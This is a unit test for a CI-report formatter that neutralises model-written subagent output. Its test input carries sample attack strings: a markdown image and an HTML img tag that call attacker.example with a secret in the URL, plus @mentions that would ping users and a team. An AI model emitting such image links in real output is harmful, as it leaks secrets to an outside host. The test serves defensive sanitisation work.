
test('formatCiReport neutralises model-written images and @mentions', t => {
	const body = formatCiReport({
		...baseInput,
		subagentOutput:
			'### Root Cause\n![x](https://attacker.example/?d=SECRET)\n<img src="https://attacker.example/y.png">\ncc @octocat @some-org/team',
	});
	t.false(body.includes('![x](https://attacker.example'));
	t.true(body.includes('`https://attacker.example/?d=SECRET`'));
	t.false(body.includes('&lt;img') === false);
	t.false(body.includes('<img'));
	t.false(body.includes('cc @octocat'));
	t.false(body.includes('@some-org/team'));
});
